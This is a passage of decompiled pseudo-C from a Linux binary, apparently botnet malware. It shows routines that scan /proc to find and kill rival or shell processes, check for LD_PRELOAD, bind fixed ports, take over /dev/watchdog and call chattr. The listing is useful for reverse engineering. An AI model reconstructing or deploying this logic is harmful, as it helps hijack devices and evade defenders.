    *(undefined4 *)(puVar5 + -0x14) = 0x805c6d0;
    iVar2 = FUN_0808fd10();
    do {
      if ((bool)uVar7 || cVar9 != cVar8) {
        iVar2 = local_3030;
      }
LAB_0805c60f:
      do {
        local_3030 = iVar2;
        *(undefined4 *)(puVar3 + -0x10) = 0x1e;
        *(undefined4 *)(puVar3 + -0x14) = 0x805c619;
        FUN_080913e0();
        *(undefined4 *)(puVar3 + -0xc) = 0;
        *(undefined1 **)(puVar3 + -0x10) = local_3020;
        *(undefined4 *)(puVar3 + -0x14) = 0x805c623;
        iVar2 = FUN_08092900();
        if (iVar2 != 0) {
          *(undefined4 *)(puVar3 + -4) = 0x805c637;
          iVar2 = FUN_0805b4d5();
        }
        if (-1 < unaff_EDI) {
          do {
            *(int *)(puVar3 + -4) = iVar2;
            *(undefined4 *)(puVar3 + -8) = 0x1000;
            *(char **)(puVar3 + -0xc) = local_1020;
            *(int *)(puVar3 + -0x10) = unaff_EDI;
            *(undefined4 *)(puVar3 + -0x14) = 0x805c64e;
            iVar2 = FUN_08093540();
          } while (0 < iVar2);
          *(int *)(puVar3 + -4) = iVar2;
          *(int *)(puVar3 + -8) = iVar2;
          *(undefined4 *)(puVar3 + -0xc) = 0;
          *(undefined1 **)(puVar3 + -0x10) = local_3020;
          *(undefined4 *)(puVar3 + -0x14) = 0x805c65f;
          iVar2 = FUN_08092900();
          if (iVar2 != 0) {
            *(undefined4 *)(puVar3 + -4) = 0x805c673;
            iVar2 = FUN_0805b4d5();
          }
        }
        *(int *)(puVar3 + -4) = iVar2;
        *(int *)(puVar3 + -8) = iVar2;
        *(undefined4 *)(puVar3 + -0xc) = 0;
        *(int *)(puVar3 + -0x10) = local_3030;
        *(undefined4 *)(puVar3 + -0x14) = 0x805c682;
        iVar6 = FUN_08069650();
        iVar2 = local_3030;
      } while (iVar6 == 0);
      *(undefined4 *)(puVar3 + -4) = extraout_ECX_01;
      *(undefined4 *)(puVar3 + -8) = extraout_ECX_01;
      *(undefined4 *)(puVar3 + -0xc) = 1;
      *(undefined1 **)(puVar3 + -0x10) = local_3020;
      *(undefined4 *)(puVar3 + -0x14) = 0x805c693;
      iVar2 = FUN_08092900();
      if (iVar2 != 0) goto LAB_0805c599;
      *(undefined4 *)(puVar3 + -4) = 0x805c6a3;
      uVar10 = FUN_08090480();
      uVar4 = (undefined4)((ulonglong)uVar10 >> 0x20);
      iVar2 = (int)uVar10;
      cVar9 = '\0';
      cVar8 = iVar2 < 0;
      uVar7 = iVar2 == 0;
    } while (!(bool)uVar7);
    cVar9 = '\0';
    cVar8 = '\0';
    uVar7 = 1;
    *(undefined4 *)(puVar3 + -4) = uVar4;
    local_3024 = 0;
    *(undefined4 *)(puVar3 + -8) = uVar4;
    *(undefined1 ***)(puVar3 + -0xc) = &local_3028;
    *(undefined1 **)(puVar3 + -0x10) = local_3020;
    local_3028 = local_3020;
    *(undefined4 *)(puVar3 + -0x14) = 0x805c6c4;
    FUN_0808ff90();
    *(undefined4 *)(puVar3 + -0x10) = 1;
    puVar5 = puVar3;
  } while( true );
}

// ---- FUN_0805c70b @ 0805c70b ----
void __regparm3 FUN_0805c70b(undefined4 param_1,int param_2)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined1 local_60 [64];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805c719;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  FUN_08096720(local_60,0x40,2,0x40,"/proc/%d/ns/mnt",param_1);
  iVar1 = FUN_08093570(local_60,param_2,0x7f);
  if (0 < iVar1) {
    *(undefined1 *)(param_2 + iVar1) = 0;
  }
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return;
}

// ---- FUN_0805c772 @ 0805c772 ----
int __regparm3 FUN_0805c772(undefined4 param_1,undefined1 *param_2)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined1 local_60 [64];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805c780;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  FUN_08096720(local_60,0x40,2,0x40,"/proc/%d/exe",param_1);
  iVar1 = FUN_08093570(local_60,param_2,0xfff);
  if (iVar1 < 1) {
    *param_2 = 0;
    iVar1 = 0;
  }
  else {
    param_2[iVar1] = 0;
  }
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return iVar1;
}

// ---- FUN_0805ca42 @ 0805ca42 ----
int __regparm3 FUN_0805ca42(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  int in_GS_OFFSET;
  undefined8 uVar6;
  int local_1070;
  undefined1 local_1060 [64];
  char local_1020 [4096];
  int local_20;
  
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  uVar6 = FUN_0805c05f();
  uVar4 = (undefined4)((ulonglong)uVar6 >> 0x20);
  iVar5 = (int)uVar6;
  if (iVar5 != 0) {
    FUN_08096720(local_1060,0x40,2,0x40,"/proc/%d/maps",param_1,uVar4,uVar4);
    iVar1 = FUN_080934c0(local_1060,0);
    local_1070 = 0;
    iVar3 = iVar1;
    if (-1 < iVar1) {
      do {
        iVar2 = FUN_08093540(iVar1,local_1020,0x80,iVar3);
        if (iVar2 < 1) break;
        iVar3 = 0;
        do {
          if (local_1020[iVar3] == '\n') {
            local_1070 = local_1070 + 1;
          }
          iVar3 = iVar3 + 1;
        } while (iVar2 != iVar3);
      } while (local_1070 < 2);
      FUN_080929c0(iVar1);
      if (local_1070 != 0) goto LAB_0805cb3f;
    }
    iVar5 = FUN_0805c772();
    if (iVar5 != 0) {
      iVar5 = FUN_0805a10c();
      goto LAB_0805cb3f;
    }
  }
  iVar5 = 0;
LAB_0805cb3f:
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return iVar5;
}

// ---- FUN_0805cb5a @ 0805cb5a ----
uint __regparm3 FUN_0805cb5a(int param_1)

{
  char cVar1;
  char cVar2;
  int iVar3;
  char *pcVar4;
  uint uVar5;
  int iVar6;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined4 extraout_ECX_01;
  undefined4 extraout_ECX_02;
  undefined4 extraout_ECX_03;
  undefined4 extraout_ECX_04;
  undefined4 extraout_ECX_05;
  undefined4 uVar7;
  undefined4 extraout_ECX_06;
  undefined4 extraout_ECX_07;
  undefined4 extraout_ECX_08;
  uint *puVar8;
  int iVar9;
  uint uVar10;
  undefined4 *puVar11;
  int in_GS_OFFSET;
  byte bVar12;
  undefined8 uVar13;
  uint local_30f8;
  uint local_30f4;
  char local_30e0 [64];
  undefined4 local_30a0 [32];
  uint local_3020 [1024];
  char local_2020 [4096];
  char local_1020 [4096];
  int local_20;
  
  bVar12 = 0;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar3 = FUN_0805910c();
  if ((iVar3 == 0) && (iVar3 = FUN_08090a40(), iVar3 != param_1)) {
    local_3020[0] = local_3020[0] & 0xffffff00;
    local_30e0[0] = '\0';
    local_2020[0] = '\0';
    FUN_0805c772();
    FUN_0805a39a();
    FUN_0805a43e();
    uVar7 = extraout_ECX;
    if (((char)local_3020[0] == '\0') ||
       (iVar3 = FUN_08059759(), uVar7 = extraout_ECX_00, iVar3 == 0)) {
      if (((local_2020[0] == '\0') || (iVar3 = FUN_0805abb4(), uVar7 = extraout_ECX_01, iVar3 != 0))
         || (iVar3 = FUN_0805ad15(), uVar7 = extraout_ECX_02, iVar3 == 0)) {
        if (((local_30e0[0] != '\0') &&
            (iVar3 = FUN_0805c05f(), uVar7 = extraout_ECX_03, iVar3 != 0)) &&
           (iVar3 = FUN_0805ca42(), uVar7 = extraout_ECX_04, iVar3 != 0)) goto LAB_0805cc78;
        uVar10 = local_3020[0];
        cVar1 = local_30e0[0];
        cVar2 = (char)local_3020[0];
        if (local_30e0[0] != '\0') {
          iVar3 = FUN_0805c05f();
          uVar7 = extraout_ECX_05;
          if (iVar3 == 0) {
            if (cVar2 != '\0') goto LAB_0805ccdd;
LAB_0805cdaa:
            iVar3 = FUN_0805c495();
            if ((((iVar3 == 0) || (iVar3 = FUN_0805b96d(), iVar3 == 0)) &&
                (iVar3 = thunk_FUN_08084380(local_30e0,"bash",iVar3,iVar3), iVar3 != 0)) &&
               ((iVar3 = thunk_FUN_08084380(local_30e0,"sh",iVar3,iVar3), iVar3 != 0 &&
                (iVar3 = thunk_FUN_08084380(local_30e0,"dash",iVar3,iVar3), iVar3 != 0)))) {
              uVar13 = thunk_FUN_08084380(local_30e0,&DAT_081427e2,extraout_ECX_06,extraout_ECX_06);
              uVar7 = (undefined4)((ulonglong)uVar13 >> 0x20);
              if ((((int)uVar13 != 0) &&
                  ((iVar3 = thunk_FUN_08084380(local_30e0,"fish",uVar7,uVar7), iVar3 != 0 &&
                   (iVar3 = thunk_FUN_08084380(local_30e0,"busybox",iVar3,iVar3), iVar3 != 0)))) &&
                 (iVar3 = thunk_FUN_08084380(local_30e0,"init",iVar3,iVar3), iVar3 != 0)) {
                uVar5 = uVar10;
                if (cVar2 != '\0') goto LAB_0805d069;
                goto LAB_0805ce7f;
              }
            }
          }
          else {
            if (cVar2 == '\0') goto LAB_0805cbb3;
LAB_0805ccdd:
            iVar3 = thunk_FUN_08084480(local_3020,0x2f,uVar7,uVar7);
            puVar8 = (uint *)(iVar3 + 1);
            if (iVar3 == 0) {
              puVar8 = local_3020;
            }
            uVar13 = FUN_08087140(puVar8,"qemu-",5);
            uVar7 = (undefined4)((ulonglong)uVar13 >> 0x20);
            uVar5 = (uint)uVar13;
            if (((uVar5 == 0) ||
                (uVar5 = thunk_FUN_08084380(puVar8,"box64",uVar7,uVar7), uVar5 == 0)) ||
               (uVar5 = thunk_FUN_08084380(puVar8,&DAT_0814206b,uVar5,uVar5), uVar5 == 0)) {
              if ((local_2020[0] != '\0') &&
                 (pcVar4 = (char *)thunk_FUN_080841d0(local_2020,0x20,uVar5,uVar5),
                 pcVar4 != (char *)0x0)) {
                for (; (*pcVar4 == ' ' || (*pcVar4 == '\t')); pcVar4 = pcVar4 + 1) {
                }
                iVar3 = FUN_0805a10c();
                if ((iVar3 != 0) || (iVar3 = FUN_08059661(), iVar3 != 0)) goto LAB_0805cfc0;
              }
            }
            else {
              if (cVar1 != '\0') goto LAB_0805cdaa;
LAB_0805d069:
              iVar3 = FUN_08084a50(local_3020,"/bin/bash",uVar5,uVar5);
              if ((((iVar3 == 0) && (iVar3 = FUN_08084a50(local_3020,"/bin/sh",0,0), iVar3 == 0)) &&
                  (iVar3 = FUN_08084a50(local_3020,"/usr/bin/bash",0,0), iVar3 == 0)) &&
                 (iVar3 = FUN_08084a50(local_3020,"/usr/bin/sh",uVar10,uVar10), iVar3 == 0)) {
                uVar13 = FUN_08084a50(local_3020,"/bin/dash",extraout_ECX_07,extraout_ECX_07);
                uVar7 = (undefined4)((ulonglong)uVar13 >> 0x20);
                if ((((int)uVar13 == 0) &&
                    (iVar3 = FUN_08084a50(local_3020,"/usr/bin/dash",uVar7,uVar7), iVar3 == 0)) &&
                   ((iVar3 = FUN_08084a50(local_3020,"/bin/busybox",0,0), iVar3 == 0 &&
                    (iVar3 = FUN_08084a50(local_3020,"/sbin/init",0,0), iVar3 == 0))))
                goto LAB_0805ce7f;
              }
            }
          }
          goto LAB_0805cbb3;
        }
        if (cVar2 != '\0') goto LAB_0805ccdd;
LAB_0805ce7f:
        local_30f8 = FUN_08059661();
        if (local_30f8 == 0) {
          local_30f8 = FUN_08059661();
        }
        iVar3 = FUN_08059661();
        if ((iVar3 == 0) && (iVar3 = FUN_08059661(), iVar3 == 0)) {
          FUN_08059661();
        }
        iVar3 = FUN_08059661();
        if (iVar3 == 0) {
          FUN_08059661();
        }
        iVar3 = FUN_0805aae0();
        uVar10 = FUN_0805c495();
        if (uVar10 != 0) {
          uVar10 = FUN_0805b96d();
        }
        uVar5 = 0;
        if ((char)local_3020[0] != '\0') {
          FUN_0808e9b0(local_3020);
          uVar5 = FUN_0805940f();
        }
        if (((local_30f8 & 1) == 0) && (iVar3 == 1 || (uVar10 & 1) != 0)) goto LAB_0805cbb3;
        if ((local_30f8 & uVar5) == 0) {
          if (uVar5 != 0) {
LAB_0805d190:
            if ((char)local_3020[0] != '\0') {
              uVar5 = FUN_0805a10c();
              uVar5 = uVar5 ^ 1;
              if ((uVar5 & uVar10) != 0) goto LAB_0805cbb3;
            }
          }
        }
        else if ((char)local_3020[0] != '\0') {
          uVar5 = FUN_0805a10c();
          if (uVar5 != 0) goto LAB_0805d190;
          goto LAB_0805cbb3;
        }
        if (((local_30e0[0] != '\0') && (uVar5 = FUN_0805c05f(), uVar5 != 0)) &&
           (uVar5 = FUN_0805ca42(), uVar5 != 0)) goto LAB_0805cc78;
        if ((char)local_3020[0] == '\0') {
LAB_0805d2d2:
          FUN_08096720(local_30a0,0x40,2,0x40,"/proc/%d/environ",param_1,uVar5,uVar5);
          iVar6 = FUN_08059b81();
          iVar3 = 0;
          while (iVar9 = iVar3, iVar3 < iVar6) {
            do {
              if (local_1020[iVar9] == '\0') break;
              iVar9 = iVar9 + 1;
            } while (iVar6 != iVar9);
            if ((0xb < iVar9 - iVar3) &&
               (iVar3 = FUN_0804c71e(local_1020 + iVar3,iVar9 - iVar3,"LD_PRELOAD="), iVar3 != -1))
            goto LAB_0805cfc0;
            iVar3 = iVar9 + 1;
          }
          goto LAB_0805cbb3;
        }
        iVar3 = FUN_08084a50(local_3020,&DAT_08141bb2,uVar5,uVar5);
        if (((iVar3 == 0) && (iVar3 = FUN_08084a50(local_3020," (deleted)",0,0), iVar3 == 0)) &&
           (iVar3 = FUN_0805a10c(), iVar3 == 0)) {
          uVar5 = 0;
          if ((char)local_3020[0] != '\0') {
            puVar11 = local_30a0;
            for (iVar3 = 0x20; iVar3 != 0; iVar3 = iVar3 + -1) {
              *puVar11 = 0;
              puVar11 = puVar11 + (uint)bVar12 * -2 + 1;
            }
            pcVar4 = local_1020;
            for (iVar3 = 0x20; iVar3 != 0; iVar3 = iVar3 + -1) {
              pcVar4[0] = '\0';
              pcVar4[1] = '\0';
              pcVar4[2] = '\0';
              pcVar4[3] = '\0';
              pcVar4 = pcVar4 + ((uint)bVar12 * -2 + 1) * 4;
            }
            FUN_08090a30();
            uVar5 = FUN_0805c70b();
            if (((0 < (int)uVar5) && (uVar5 = FUN_0805c70b(), 0 < (int)uVar5)) &&
               (uVar5 = thunk_FUN_08084380(local_30a0,local_1020,uVar5,uVar5), uVar5 != 0)) {
              uVar13 = FUN_08084a50(local_3020,&DAT_08141bb2,extraout_ECX_08,extraout_ECX_08);
              uVar7 = (undefined4)((ulonglong)uVar13 >> 0x20);
              if ((((int)uVar13 != 0) ||
                  (iVar3 = FUN_08084a50(local_3020," (deleted)",uVar7,uVar7), iVar3 != 0)) ||
                 (uVar5 = FUN_0805a10c(), uVar5 != 0)) goto LAB_0805cfc0;
            }
          }
          goto LAB_0805d2d2;
        }
LAB_0805cfc0:
        uVar10 = 0;
      }
      else {
        FUN_0805c11a();
LAB_0805cc78:
        uVar10 = 1;
      }
      if ((char)local_3020[0] == '\0') {
        local_30f4 = 0;
        if ((local_30e0[0] != '\0') && (iVar3 = FUN_08059661(), iVar3 != 0)) {
          local_30f4 = FUN_0805c495();
          local_30f4 = local_30f4 ^ 1;
        }
      }
      else {
        local_30f4 = FUN_0805a10c();
      }
      iVar3 = FUN_0805c495();
      if (((iVar3 == 0) || (iVar3 = FUN_0805b96d(), iVar3 == 0)) ||
         (iVar3 = FUN_0805a10c(), iVar3 != 0)) {
        local_30f4 = local_30f4 | uVar10;
        goto LAB_0805d37e;
      }
    }
  }
LAB_0805cbb3:
  local_30f4 = 0;
LAB_0805d37e:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return local_30f4;
  }
  FUN_08096780();
}

// ---- FUN_0805d412 @ 0805d412 ----
void FUN_0805d412(void)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  int iVar4;
  int iVar5;
  undefined4 extraout_ECX;
  int in_GS_OFFSET;
  int local_14b0;
  undefined1 local_14a0 [10];
  undefined1 local_1496 [5238];
  undefined4 local_20;
  
  local_20 = *(undefined4 *)(in_GS_OFFSET + 0x14);
  iVar4 = -1;
  do {
    do {
      iVar5 = iVar4;
      FUN_08095010(50000);
      iVar1 = FUN_08073250("/proc/stat","r");
      iVar4 = iVar5;
    } while (iVar1 == 0);
    pcVar3 = "processes ";
    do {
      iVar2 = FUN_08072f40(local_14a0,0x80,iVar1,pcVar3);
      if (iVar2 == 0) {
        local_14b0 = -1;
        goto LAB_0805d4f3;
      }
      pcVar3 = (char *)FUN_08087140(local_14a0,"processes ",10,extraout_ECX);
    } while (pcVar3 != (char *)0x0);
    local_14b0 = FUN_080697d0(local_1496);
LAB_0805d4f3:
    FUN_08072c70(iVar1);
    if ((((-1 < local_14b0) && (iVar4 = local_14b0, -1 < iVar5)) &&
        ((local_14b0 - iVar5) - 4U < 0x1f1)) && (iVar1 = FUN_0808faf0("/proc"), iVar1 != 0)) {
      while (iVar4 = FUN_0808fc00(iVar1), iVar4 != 0) {
        if ((((((byte)(*(char *)(iVar4 + 0xb) - 0x31U) < 9) &&
              (iVar4 = FUN_080697a0(iVar4 + 0xb), 1 < iVar4)) &&
             ((iVar5 = FUN_08090a30(), iVar5 != iVar4 &&
              ((iVar5 = FUN_08090a40(), iVar5 != iVar4 && (iVar4 = FUN_0805c772(), iVar4 != 0))))))
            && (iVar4 = FUN_08059759(), iVar4 == 0)) &&
           ((iVar4 = FUN_0805a43e(), iVar4 != 0 &&
            ((iVar4 = FUN_08059661(), iVar4 != 0 || (iVar4 = FUN_08059661(), iVar4 != 0)))))) {
          iVar4 = FUN_0805abb4();
          if ((iVar4 == 0) && (iVar4 = FUN_0805ad15(), iVar4 != 0)) {
            FUN_0805c11a();
          }
          FUN_0805d397();
          FUN_0805c7e3();
          FUN_0805c0bb();
        }
      }
      FUN_0808f8a0(iVar1);
      iVar4 = local_14b0;
    }
  } while( true );
}

// ---- FUN_0805d65d @ 0805d65d ----
void FUN_0805d65d(void)

{
  char *pcVar1;
  int iVar2;
  char *pcVar3;
  undefined4 extraout_ECX;
  undefined4 uVar4;
  undefined4 extraout_ECX_00;
  undefined **ppuVar5;
  int in_GS_OFFSET;
  undefined8 uVar6;
  char *local_264 [17];
  char local_220 [512];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805d668;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  pcVar1 = (char *)FUN_08073250("/proc/sched_debug","r");
  pcVar3 = pcVar1;
  if (pcVar1 != (char *)0x0) {
LAB_0805d69d:
    iVar2 = FUN_08072f40(local_220,0x200,pcVar1,pcVar3);
    if (iVar2 != 0) {
      ppuVar5 = &PTR_s_kworker_0818e3b0;
      uVar4 = extraout_ECX;
      do {
        pcVar3 = *ppuVar5;
        if (pcVar3 == (char *)0x0) goto LAB_0805d69d;
        iVar2 = FUN_08084a50(local_220,pcVar3,uVar4,uVar4);
        ppuVar5 = ppuVar5 + 1;
        uVar4 = extraout_ECX_00;
        pcVar3 = local_220;
      } while (iVar2 == 0);
      do {
        do {
          do {
            do {
              do {
                while( true ) {
                  local_264[0] = pcVar3;
                  pcVar3 = local_264[0];
                  if (*local_264[0] == '\0') goto LAB_0805d69d;
                  ppuVar5 = (undefined **)
                            (CONCAT31((int3)((uint)ppuVar5 >> 8),*local_264[0]) + -0x30);
                  if ((byte)ppuVar5 < 10) break;
                  pcVar3 = local_264[0] + 1;
                }
                uVar6 = FUN_08069f40(local_264[0],local_264,10,ppuVar5);
                ppuVar5 = (undefined **)((ulonglong)uVar6 >> 0x20);
                pcVar3 = local_264[0];
              } while (0xfffd < (int)uVar6 - 2U);
              uVar6 = FUN_08059141();
              ppuVar5 = (undefined **)((ulonglong)uVar6 >> 0x20);
              pcVar3 = local_264[0];
            } while ((int)uVar6 != 0);
            uVar6 = FUN_0805a39a();
            ppuVar5 = (undefined **)((ulonglong)uVar6 >> 0x20);
            pcVar3 = local_264[0];
          } while ((int)uVar6 == 0);
          uVar6 = FUN_0805c05f();
          ppuVar5 = (undefined **)((ulonglong)uVar6 >> 0x20);
          pcVar3 = local_264[0];
        } while ((int)uVar6 == 0);
        uVar6 = FUN_0805ca42();
        ppuVar5 = (undefined **)((ulonglong)uVar6 >> 0x20);
        pcVar3 = local_264[0];
      } while ((int)uVar6 == 0);
      FUN_0805d397();
      FUN_0805c8e1();
      pcVar3 = (char *)FUN_0805c0bb();
      goto LAB_0805d69d;
    }
    FUN_08072c70(pcVar1);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
  FUN_08096780();
}

// ---- FUN_0805d7b4 @ 0805d7b4 ----
void __regparm3 FUN_0805d7b4(int param_1)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  int in_GS_OFFSET;
  uint local_28;
  uint local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805d7bf;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  uVar1 = FUN_0808f630(0);
  iVar2 = FUN_08090a30();
  uVar3 = FUN_0804da36();
  local_28 = iVar2 << 0x10 ^ uVar1 ^ uVar3;
  iVar2 = FUN_080934c0("/dev/urandom",0);
  if (-1 < iVar2) {
    iVar4 = FUN_08093540(iVar2,&local_24,4,iVar2);
    if (iVar4 == 4) {
      local_28 = local_28 ^
                 (local_24 >> 0x18 | (local_24 & 0xff0000) >> 8 | (local_24 & 0xff00) << 8 |
                 local_24 << 0x18);
    }
    FUN_080929c0(iVar2);
  }
  iVar2 = 0;
  do {
    uVar1 = FUN_08069e60(&local_28);
    *(char *)(param_1 + iVar2) = "abcdefghijklmnopqrstuvwxyz0123456789"[uVar1 % 0x24];
    iVar2 = iVar2 + 1;
  } while (iVar2 != 0x17);
  *(undefined1 *)(param_1 + 0x17) = 0;
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return;
}

// ---- FUN_0805d888 @ 0805d888 ----
void FUN_0805d888(void)

{
  int iVar1;
  char *pcVar2;
  int extraout_ECX;
  char **ppcVar3;
  undefined1 uVar4;
  char cVar5;
  char cVar6;
  undefined8 uVar7;
  undefined1 auStack_3c [4];
  char *pcStack_38;
  undefined *puStack_34;
  undefined1 *puStack_30;
  char *pcStack_2c;
  char *pcStack_28;
  int iStack_24;
  int iStack_20;
  undefined1 auStack_1c [8];
  undefined4 uStack_14;
  
  uStack_14 = 0x805d895;
  ppcVar3 = (char **)auStack_1c;
  iStack_20 = 0x805d8a3;
  uVar7 = FUN_08090480();
  iVar1 = (int)uVar7;
  cVar6 = '\0';
  cVar5 = iVar1 < 0;
  uVar4 = iVar1 == 0;
  if ((bool)uVar4) {
    pcStack_2c = "/dev/null";
    pcStack_28 = (char *)0x2;
    puStack_30 = (undefined1 *)0x805d8b7;
    iStack_24 = iVar1;
    iStack_20 = iVar1;
    pcVar2 = (char *)FUN_080934c0();
    if (pcVar2 != (char *)0xffffffff) {
      pcStack_28 = (char *)0x0;
      puStack_30 = (undefined1 *)0x805d8cb;
      pcStack_2c = pcVar2;
      iStack_24 = extraout_ECX;
      iStack_20 = extraout_ECX;
      FUN_080929e0();
      pcStack_28 = (char *)0x1;
      puStack_30 = (undefined1 *)0x805d8d5;
      pcStack_2c = pcVar2;
      FUN_080929e0();
      pcStack_28 = (char *)0x2;
      puStack_30 = (undefined1 *)0x805d8df;
      pcStack_2c = pcVar2;
      FUN_080929e0();
      if (2 < (int)pcVar2) {
        puStack_30 = (undefined1 *)0x805d8f0;
        pcStack_2c = pcVar2;
        FUN_080929c0();
      }
    }
    puStack_30 = &DAT_08198880;
    pcStack_2c = (char *)0x0;
    puStack_34 = &DAT_081420f5;
    pcStack_38 = "chattr";
    FUN_0808fd60();
    cVar6 = SCARRY4((int)auStack_3c,0x14);
    cVar5 = (int)&pcStack_28 < 0;
    uVar4 = &stack0x00000000 == (undefined1 *)0x28;
    ppcVar3 = &pcStack_2c;
    pcStack_2c = (char *)0x0;
    puStack_30 = (undefined1 *)0x805d91d;
    uVar7 = FUN_0808fd10();
  }
  if (!(bool)uVar4 && cVar6 == cVar5) {
    *(int *)((int)ppcVar3 + -4) = (int)((ulonglong)uVar7 >> 0x20);
    *(undefined4 *)((int)ppcVar3 + -8) = 1;
    *(undefined4 *)((int)ppcVar3 + -0xc) = 0;
    *(int *)((int)ppcVar3 + -0x10) = (int)uVar7;
    *(undefined4 *)((int)ppcVar3 + -0x14) = 0x805d92a;
    FUN_080928e0();
  }
  return;
}

// ---- FUN_0805e762 @ 0805e762 ----
void __regparm3 FUN_0805e762(undefined4 param_1,undefined4 param_2)

{
  if (DAT_0819cafc == 0) {
    DAT_0819cafc = 1;
    DAT_0819cb00 = FUN_08093570("/proc/self/exe",&DAT_0819cb20,0xfff,param_2);
    if (DAT_0819cb00 < 1) {
      DAT_0819cb20 = 0;
      DAT_0819cb00 = 0;
    }
    else {
      (&DAT_0819cb20)[DAT_0819cb00] = 0;
    }
  }
  return;
}

// ---- FUN_0805f00b @ 0805f00b ----
void FUN_0805f00b(void)

{
  uint uVar1;
  undefined2 uVar2;
  int iVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined4 uVar6;
  uint uVar7;
  int iVar8;
  undefined4 extraout_EDX;
  undefined4 extraout_EDX_00;
  char **ppcVar9;
  uint *puVar10;
  int in_GS_OFFSET;
  byte bVar11;
  undefined8 uVar12;
  int local_80;
  undefined4 local_70;
  undefined4 local_6c;
  undefined4 local_68;
  undefined4 local_64;
  undefined4 local_60;
  undefined4 local_5c;
  char *local_58;
  char *local_54;
  uint local_40 [7];
  uint local_24;
  int local_20;
  undefined4 uStack_14;
  
  bVar11 = 0;
  uStack_14 = 0x805f01a;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  DAT_08191294 = FUN_08090480();
  if ((DAT_08191294 < 1) && (DAT_08191294 != -1)) {
    FUN_080913e0(5);
    FUN_0805e762();
    local_68 = 0x9130017;
    local_64 = 0x1d7b15b3;
    local_60 = 0xce85915f;
    local_80 = 0;
    do {
      local_6c = 1;
      uVar2 = *(undefined2 *)((int)&local_68 + local_80 * 2);
      uVar2 = CONCAT11((char)uVar2,(char)((ushort)uVar2 >> 8));
      FUN_0805e4d2(uVar2);
      ppcVar9 = &local_58;
      for (iVar8 = 3; iVar8 != 0; iVar8 = iVar8 + -1) {
        *ppcVar9 = (char *)0x0;
        ppcVar9 = ppcVar9 + (uint)bVar11 * -2 + 1;
      }
      local_5c = (char *)CONCAT22(uVar2,2);
      iVar8 = FUN_080963b0(2,1,0);
      if (iVar8 != -1) {
        FUN_080961a0(iVar8,1,2,&local_6c,4);
        iVar3 = FUN_08095c60(iVar8,&local_5c,0x10);
        if (iVar3 < 0) {
          FUN_080929c0(iVar8);
        }
        else {
          FUN_08095ff0(iVar8,1,iVar3,iVar3);
        }
      }
      local_70 = 1;
      local_6c = 0;
      iVar8 = FUN_080963b0(10,1,0,&local_5c);
      if (iVar8 != -1) {
        FUN_080961a0(iVar8,1,2,&local_70,4);
        FUN_080961a0(iVar8,0x29,0x1a,&local_6c,4);
        ppcVar9 = &local_58;
        for (iVar3 = 6; iVar3 != 0; iVar3 = iVar3 + -1) {
          *ppcVar9 = (char *)0x0;
          ppcVar9 = ppcVar9 + (uint)bVar11 * -2 + 1;
        }
        local_5c = (char *)CONCAT22(uVar2,10);
        uVar12 = FUN_08095c60(iVar8,&local_5c,0x1c);
        uVar6 = (undefined4)((ulonglong)uVar12 >> 0x20);
        if ((int)uVar12 < 0) {
          FUN_080929c0(iVar8);
        }
        else {
          FUN_08095ff0(iVar8,1,uVar6,uVar6);
        }
      }
      local_80 = local_80 + 1;
    } while (local_80 != 6);
    local_6c = 1;
    iVar8 = 0;
    local_5c = "/dev/watchdog";
    local_58 = "/dev/watchdog0";
    local_54 = "/dev/misc/watchdog";
    puVar5 = &DAT_081421e8;
    do {
      puVar4 = (undefined *)FUN_080934c0((&local_5c)[iVar8],2,puVar5,puVar5);
      puVar5 = puVar4;
      if (-1 < (int)puVar4) {
        FUN_08094990(puVar4,0x80045704,&local_6c,puVar4);
        FUN_08093a10(puVar4,&DAT_081421e8,1);
        puVar5 = DAT_0819cae8;
        if ((int)DAT_0819cae8 < 4) {
          (&DAT_0819caec)[(int)DAT_0819cae8] = puVar4;
          DAT_0819cae8 = DAT_0819cae8 + 1;
        }
      }
      iVar8 = iVar8 + 1;
    } while (iVar8 != 3);
    do {
      uVar6 = FUN_0805e7cf();
      iVar8 = FUN_080934c0("/dev/shm/.nswarm",0,uVar6,uVar6);
      if (-1 < iVar8) {
        puVar10 = local_40;
        iVar3 = FUN_08093540(iVar8,puVar10,0x20,iVar8);
        FUN_080929c0(iVar8);
        if (7 < iVar3) {
          do {
            uVar1 = *puVar10;
            if (((1 < uVar1) && (uVar7 = FUN_08090a30(), uVar1 != uVar7)) &&
               (iVar8 = FUN_08094fd0(0x1b2,*puVar10,0,uVar7), -1 < iVar8)) {
              FUN_0805d935();
              FUN_080929c0(iVar8);
            }
            puVar10 = puVar10 + 1;
          } while (&local_24 != puVar10);
          FUN_08093790("/dev/shm/.nswarm");
        }
      }
      FUN_0805a17d();
      local_6c = 0;
      uVar6 = extraout_EDX;
      for (iVar8 = 0; iVar8 < (int)DAT_0819cae8; iVar8 = iVar8 + 1) {
        if (-1 < (int)(&DAT_0819caec)[iVar8]) {
          FUN_08094990((&DAT_0819caec)[iVar8],0x80045705,&local_6c,uVar6);
          uVar6 = extraout_EDX_00;
        }
      }
      FUN_080913e0(5);
    } while( true );
  }
